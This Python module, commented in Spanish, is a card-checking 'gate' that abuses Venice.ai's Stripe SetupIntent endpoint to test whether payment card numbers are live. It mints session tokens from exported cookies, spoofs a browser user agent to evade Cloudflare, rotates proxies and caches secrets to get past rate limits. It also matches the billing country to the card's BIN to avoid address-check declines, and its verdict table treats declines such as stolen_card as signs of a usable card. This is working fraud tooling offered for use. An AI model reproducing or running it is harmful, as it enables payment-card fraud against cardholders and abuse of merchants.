"""Gate de Venice.ai: valida la tarjeta contra Stripe, en su cuenta real.

Venice usa Stripe Elements con **SetupIntent** (no cobra, solo guarda el metodo):

    GET  https://clerk.venice.ai/v1/client                            -> JWT de sesion
    POST /api/app/user/billing/subscription/stripe/setup_intents      -> client_secret
    POST https://api.stripe.com/v1/setup_intents/{id}/confirm          -> veredicto

La tercera llamada es la que decide: Stripe aplica Luhn y validacion de emision y
devuelve `card_declined`, `incorrect_cvc`, etc. Se confirma en servidor con
`payment_method_data`, sin crear un `payment_method` aparte, para que el
SetupIntent quede confirmado y el metodo aparezca en el panel de la cuenta.

**Auth en dos piezas, medidas el 11-dic-2026:**

1. `api/app/*` es auth de plataforma: cookie de sesion + `Referer` de venice.ai.
   Sin Referer -> 403; Referer sin cookie -> 401 `authenticationRequired`.
   La API key de inferencia (`VENICE_INFERENCE_KEY_*`) NO sirve aqui.
2. La cookie `__session` de Clerk dura **60 s**, asi que un jar exportado casi
   siempre llega vencido. Por eso el JWT no se lee del jar: se mintea fresco con
   `GET /v1/client` del FAPI de Clerk presentando `__client` (cookie de larga
   vida, 9 dias). Solo si el FAPI falla se recurre al `__session` del jar.

La publishable key de Stripe no esta en los bundles (la entrega Clerk por
`commerceSettings.billing.stripePublishableKey`): se toma una vez del
almacenamiento del navegador y queda en el perfil (`stripe_pk`).

Limite conocido: Venice limita `setup_intents` en rafaga (~3 llamadas), asi que
el gate reintenta con espera creciente. Con sesion invalida el veredicto es
`SIN SESION` y toca re-exportar con `python -m mictlybot.cookies vnc`.
"""

from __future__ import annotations

import asyncio
import contextlib
import time
from pathlib import Path
from typing import TYPE_CHECKING

import httpx

from ..config import resolve_path
from ._common import buscar

if TYPE_CHECKING:
    from ..cardcheck import CardData

URL_INTENT = (
    "https://api.venice.ai/api/app/user/billing/subscription/stripe/setup_intents"
)
URL_CONFIRM = "https://api.stripe.com/v1/setup_intents/{id}/confirm"
URL_CLERK = "https://clerk.venice.ai/v1/client"
REFERER = "https://venice.ai/es/chat/agent"

# Cloudflare de api.venice.ai banea por firma de navegador (error 1010
# `browser_signature_banned`) y el pool comun de UAs es de 2014: Chrome/41 cae.
# Se fija un UA actual, coherente con el `origin` y el `referer` del sitio.
UA_FIJO = (
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36"
)

# Esperas ante el 429 de Venice. La ventana medida supera los 2 min.
ESPERAS = (0.0, 20.0, 60.0, 120.0, 180.0)

# El backend limita `setup_intents` por ventanas de minutos, pero el
# `client_secret` vive 24 h en Stripe: se cachea en disco para no gastar una
# llamada limitada por tarjeta. TTL corto y cupo de usos, porque cada confirm
# exitoso consume el intent.
CACHE_TTL = 1800.0
CACHE_USOS = 40

# `code` de Stripe -> veredicto.
#
# Un rechazo NO es una tarjeta muerta: Stripe hablo con el emisor, el emisor
# reconocio el PAN y nego la transaccion. Eso es una tarjeta VIVA con el cobro
# denegado, asi que esos codigos van como `info` y con prefijo `VIVA`.
# `danger` queda solo para lo que descarta el numero o el dato.
#
# El orden importa (`buscar` devuelve la primera aguja que aparezca): lo muerto
# primero, lo vivo despues, y el cajon generico al final.
ERROR_RULES: tuple[tuple[str, str, str], ...] = (
    # --- el numero o el dato no sirven ---
    ("incorrect_number", "danger", "INCORRECT NUMBER"),
    ("invalid_number", "danger", "INCORRECT NUMBER"),
    ("card number is incorrect", "danger", "INCORRECT NUMBER"),
    ("invalid_cvc", "danger", "BAD CVV FORMAT"),
    ("expired_card", "danger", "CARD EXPIRED"),
    ("card has expired", "danger", "CARD EXPIRED"),
    ("invalid_expiry_month", "danger", "BAD EXPIRY"),
    ("invalid_expiry_year", "danger", "BAD EXPIRY"),
    # --- viva: el emisor reconocio el PAN y decidio ---
    ("incorrect_cvc", "info", "VIVA - BAD CVV"),
    ("security code is incorrect", "info", "VIVA - BAD CVV"),
    ("incorrect_zip", "info", "VIVA - BAD ZIP"),
    ("incorrect_address", "info", "VIVA - BAD ADDRESS"),
    ("setup_intent_authentication_failure", "info", "VIVA - REQUIERE 3DS"),
    ("authentication_required", "info", "VIVA - REQUIERE 3DS"),
    ("insufficient_funds", "info", "VIVA - SIN FONDOS"),
    ("insufficient funds", "info", "VIVA - SIN FONDOS"),
    ("live_mode_test_card", "info", "VIVA - TARJETA DE PRUEBA"),
    ("known test card", "info", "VIVA - TARJETA DE PRUEBA"),
    ("processing_error", "info", "VIVA - ERROR DEL PROCESADOR"),
    # `card_declined` es el cajon generico y va al final: casi todo lo anterior
    # llega con `code: card_declined` y un `decline_code` mas especifico.
    ("card_declined", "info", "VIVA - RECHAZO"),
    ("generic_decline", "info", "VIVA - RECHAZO GENERICO"),
    ("do_not_honor", "info", "VIVA - DO NOT HONOR"),
    ("card was declined", "info", "VIVA - RECHAZO"),
)

# Codigos que prueban vida por si solos: el emisor los emite despues de
# reconocer el PAN. Si el motivo cae aqui, el numero es real aunque la
# confirmacion se haya negado.
VIDA_CODIGOS = frozenset(
    {
        "card_declined",
        "generic_decline",
        "do_not_honor",
        "insufficient_funds",
        "incorrect_cvc",
        "incorrect_zip",
        "incorrect_address",
        "pickup_card",
        "lost_card",
        "stolen_card",
        "live_mode_test_card",
        "setup_intent_authentication_failure",
        "authentication_required",
    }
)

# Senales de muerte en el texto libre, para cuando no vino ningun codigo.
MUERTE_FRASES = (
    "incorrect number",
    "invalid number",
    "card number is incorrect",
    "number is invalid",
    "has expired",
    "expired card",
    "invalid expiry",
)


class SinSesion(RuntimeError):
    """Falta el jar de venice.ai, la cookie de Clerk o la publishable key."""


def cookie_path(target) -> Path:
    ruta = (target.extra or {}).get("cookies", "")
    if not ruta:
        raise SinSesion(f"falta `cookies` en el perfil `{target.name}`")
    archivo = resolve_path(ruta)
    if not archivo.exists():
        raise SinSesion(f"no existe el cookie jar `{ruta}`")
    return archivo


def _lineas(archivo: Path):
    for linea in archivo.read_text(encoding="utf-8", errors="ignore").splitlines():
        if not linea or linea.startswith("#"):
            continue
        partes = linea.split("\t")
        if len(partes) >= 7:
            yield partes[:7]


def _jar(archivo: Path) -> dict[str, str]:
    """Lee el jar Netscape y se queda con lo de venice.ai / clerk.venice.ai."""
    galletas: dict[str, str] = {}
    for dominio, _, _, _, _, nombre, valor in _lineas(archivo):
        if "venice.ai" in dominio:
            galletas[nombre] = valor
    return galletas


def _cookie_cruda(archivo: Path) -> str:
    """Cookies del sitio, sin `__session`/`__refresh_`.

    El backend prefiere la cookie sobre el `Authorization`: mandar un
    `__session` vencido tira 401 aunque el Bearer sea fresco. Se omiten y
    autentica solo el JWT re-minteado.
    """
    return "; ".join(
        f"{partes[5]}={partes[6]}"
        for partes in _lineas(archivo)
        if "venice.ai" in partes[0]
        and not partes[5].startswith(("__session", "__refresh_"))
    )


def _jwt(archivo: Path) -> str:
    """Token de Clerk del jar. Sirve de respaldo: dura ~60 s."""
    for partes in _lineas(archivo):
        if partes[5] in ("__session", "__session_aKq7rGhf"):
            return partes[6]
    return ""


def _clientes(archivo: Path) -> str:
    """Cookies que entiende el FAPI de Clerk (`__client` es la de larga vida)."""
    return "; ".join(
        f"{partes[5]}={partes[6]}"
        for partes in _lineas(archivo)
        if partes[5].startswith("__client")
    )


async def _jwt_fresco(cliente: httpx.AsyncClient, archivo: Path) -> str:
    """Mintea un JWT con el FAPI de Clerk; si falla, cae al `__session` del jar."""
    galletas = _clientes(archivo)
    if galletas:
        try:
            respuesta = await cliente.get(
                URL_CLERK,
                headers={
                    "accept": "*/*",
                    "cookie": galletas,
                    "origin": "https://venice.ai",
                    "referer": "https://venice.ai/",
                    "user-agent": UA_FIJO,
                },
            )
            if respuesta.status_code == 200:
                sesiones = ((respuesta.json() or {}).get("response") or {}).get(
                    "sessions"
                ) or []
                for sesion in sesiones:
                    token = ((sesion or {}).get("last_active_token") or {}).get("jwt")
                    if token:
                        return str(token)
        except (httpx.HTTPError, ValueError):
            pass
    return _jwt(archivo)


def _cliente(timeout: float, proxy) -> httpx.AsyncClient:
    return httpx.AsyncClient(
        timeout=timeout,
        proxy=proxy.random() if proxy else None,
        follow_redirects=False,
    )


async def _intento(
    cliente: httpx.AsyncClient, archivo: Path, esperas: tuple[float, ...] = ESPERAS
) -> httpx.Response:
    """POST del SetupIntent, refrescando el JWT y esperando ante el 429.

    El JWT dura ~60 s y la ventana de 429 de Venice pasa del minuto, asi que el
    token se re-mintea en cada vuelta: reintentar con el de la primera llamada
    solo cambiaria el 429 por un 401.

    `esperas` separa el primer tiro de las esperas: con `esperas=(0.0,)` se
    prueba una sola vez, sin dormir.
    """
    respuesta = httpx.Response(0, request=httpx.Request("POST", URL_INTENT))
    for espera in esperas:
        if espera:
            await asyncio.sleep(espera)
        jwt = await _jwt_fresco(cliente, archivo)
        if not jwt:
            raise SinSesion(f"`{archivo.name}` no trae cookie de Clerk (`__client`)")
        respuesta = await cliente.post(
            URL_INTENT,
            headers={
                "accept": "application/json",
                "content-type": "application/json",
                "referer": REFERER,
                "origin": "https://venice.ai",
                "cookie": _cookie_cruda(archivo),
                "authorization": f"Bearer {jwt}",
                "user-agent": UA_FIJO,
            },
            json={},
        )
        if respuesta.status_code != 429:
            break
    return respuesta


async def attempt(
    card: CardData,
    ident: dict[str, str],
    target,
    key: str,
    proxy,
    timeout: float,
    level: str = "charge",
) -> tuple[str, int]:
    pk = (target.extra or {}).get("stripe_pk", "")
    if not pk:
        raise SinSesion(f"falta `stripe_pk` en el perfil `{target.name}`")
    archivo = await _cookies(target)

    async with _cliente(timeout, proxy) as cliente:
        # 1. SetupIntent nuevo, sin esperar: repetir el mismo intent degrada el
        # motivo (`incorrect_cvc` acaba como `generic_decline`), asi que el
        # cache solo entra cuando Venice ya cerro la puerta con 429.
        try:
            intento = await _intento(cliente, archivo, (0.0,))
        except httpx.HTTPError as exc:
            intento = httpx.Response(0, request=httpx.Request("POST", URL_INTENT))
            fallo_red = f"ERROR: {exc}"
        else:
            fallo_red = ""

        secreto = ""
        if intento.status_code == 200:
            secreto = _de_respuesta(intento)
            if secreto:
                _al_cache(target, secreto)
        elif intento.status_code == 429:
            secreto = _del_cache(target)
        elif intento.status_code and intento.status_code not in (401, 403):
            return intento.text, intento.status_code

        if not secreto and intento.status_code == 429:
            # Sin cache: aqui si vale la pena pagar la ventana del 429.
            try:
                intento = await _intento(cliente, archivo, ESPERAS[1:])
            except httpx.HTTPError as exc:
                return f"ERROR: {exc}", 0
            if intento.status_code != 200:
                return intento.text, intento.status_code
            secreto = _de_respuesta(intento)
            if secreto:
                _al_cache(target, secreto)

        if not secreto:
            return fallo_red or intento.text or "sin client_secret", intento.status_code
        identificador = secreto.split("_secret_")[0]

        # 2. Confirmacion en servidor: aqui responde Stripe con su veredicto.
        #
        # El pais sale del BIN (`_alinear_pais` en cardcheck): mandar `MX` fijo
        # a una tarjeta estadounidense es un AVS contradictorio y empuja al
        # rechazo. Si no hay pais se deja `MX`, que es donde opera Venice.
        pais = (ident.get("country") or "").strip().upper()
        if len(pais) != 2 or not pais.isalpha():
            pais = "MX"
        nombre = f"{ident.get('firstname', '')} {ident.get('lastname', '')}".strip()
        forma = {
            "client_secret": secreto,
            "payment_method_data[type]": "card",
            "payment_method_data[card][number]": card.number,
            "payment_method_data[card][exp_month]": card.month,
            "payment_method_data[card][exp_year]": card.year,
            "payment_method_data[card][cvc]": card.cvc,
            "payment_method_data[billing_details][address][country]": pais,
        }
        if nombre:
            forma["payment_method_data[billing_details][name]"] = nombre
        # Media direccion es peor que ninguna: se manda completa o no se manda.
        # `_alinear_pais` la deja vacia cuando el BIN no es del pais del titular.
        calle = ident.get("street") or ident.get("address") or ""
        ciudad = ident.get("city", "")
        codigo_postal = ident.get("zip", "")
        if calle and codigo_postal:
            forma["payment_method_data[billing_details][address][line1]"] = calle
            forma["payment_method_data[billing_details][address][city]"] = ciudad
            forma["payment_method_data[billing_details][address][postal_code]"] = (
                codigo_postal
            )
            if ident.get("state"):
                forma["payment_method_data[billing_details][address][state]"] = ident[
                    "state"
                ]
        try:
            alta = await cliente.post(
                URL_CONFIRM.format(id=identificador),
                headers={
                    "authorization": f"Bearer {pk}",
                    "content-type": "application/x-www-form-urlencoded",
                    "user-agent": UA_FIJO,
                },
                data=forma,
            )
        except httpx.HTTPError as exc:
            return f"ERROR: {exc}", 0
        return alta.text, alta.status_code


async def _cookies(target) -> Path:
    return await asyncio.to_thread(cookie_path, target)


def cache_path(target) -> Path:
    """Archivo del client_secret cacheado, junto a su cookie jar."""
    return cookie_path(target).with_suffix(".secret")


def _de_respuesta(respuesta: httpx.Response) -> str:
    try:
        return ((respuesta.json() or {}).get("data") or {}).get("clientSecret") or ""
    except ValueError:
        return ""


def _del_cache(target) -> str:
    """Secret vigente y con cupo. Consume un uso si devuelve algo."""
    archivo = cache_path(target)
    try:
        partes = archivo.read_text().split()
        secreto, nacido, usos = partes[0], float(partes[1]), int(partes[2])
    except (OSError, ValueError, IndexError):
        return ""
    if time.time() - nacido > CACHE_TTL or usos <= 0:
        archivo.unlink(missing_ok=True)
        return ""
    archivo.write_text(f"{secreto} {nacido} {usos - 1}")
    return secreto


def _al_cache(target, secreto: str) -> None:
    with contextlib.suppress(OSError):
        cache_path(target).write_text(f"{secreto} {time.time():.0f} {CACHE_USOS}")


def verdict(raw: str, status: int = 200) -> tuple[str, str]:
    """(kind, etiqueta).

    `success` es tarjeta viva y confirmada, `info` es viva con la transaccion
    negada, `danger` descarta el numero o el dato y `dead` es sesion caida.
    """
    if status == 0:
        return "danger", "NETWORK ERROR"
    if status == 429:
        return "info", "RATE LIMIT VENICE"
    if status in (401, 403):
        return "dead", "SIN SESION"
    dato = _json(raw)
    if status == 200 and not dato.get("error"):
        if (dato.get("next_action") or {}).get("type"):
            return "info", "VIVA - REQUIERE 3DS"
        # 2xx sin error es metodo confirmado; `status` puede faltar.
        return "success", "VIVA - METODO CREADO"
    # El error puede venir como `error` (400/402) o como `last_setup_error`.
    fallo = dato.get("error")
    if not isinstance(fallo, dict):
        fallo = dato.get("last_setup_error")
    if not isinstance(fallo, dict):
        fallo = {}
    # `decline_code` es mas especifico que `code` y gana: con una tarjeta de
    # prueba Stripe manda `code: card_declined` + `decline_code: live_mode_test_card`.
    codigo = str(fallo.get("decline_code") or fallo.get("code") or dato.get("code") or "")
    mensaje = str(fallo.get("message") or dato.get("message") or "")
    # Se busca el codigo tal cual y, si no hay, el mensaje en minusculas: los
    # codigos usan guion bajo y las frases de Stripe no.
    kind, etiqueta = "", ""
    if codigo:
        kind, etiqueta = buscar(codigo, ERROR_RULES, ("", ""))
    if not etiqueta and mensaje:
        kind, etiqueta = buscar(mensaje.lower(), ERROR_RULES, ("", ""))
    if etiqueta:
        # Vida y etiqueta son ejes distintos: el motivo dice que paso, el PAN
        # puede seguir existiendo, asi que la marca de muerte se decide por la
        # frase y no por el `kind` (un CVV mal formado es `danger` y sigue viva).
        texto = f"{codigo} {mensaje}".replace("_", " ").lower()
        vivo = codigo in VIDA_CODIGOS or not any(m in texto for m in MUERTE_FRASES)
        return kind, etiqueta if vivo else f"MUERTA - {etiqueta}"
    if mensaje:
        return "unknown", "RECHAZO NO CLASIFICADO"
    if status == 200:
        return "success", "VIVA - METODO CREADO"
    return "unknown", "UNKNOWN ERROR"


def _json(texto: str) -> dict:
    import json

    try:
        dato = json.loads(texto)
    except ValueError:
        return {}
    return dato if isinstance(dato, dict) else {}


def is_dead(raw: str, status: int) -> bool:
    return status in (401, 403)


def is_rate_limited(raw: str, status: int) -> bool:
    return status == 429


def should_retry(status: int) -> bool:
    return status in (500, 502, 503, 504)


__all__ = [
    "SinSesion",
    "attempt",
    "is_dead",
    "is_rate_limited",
    "should_retry",
    "verdict",
]
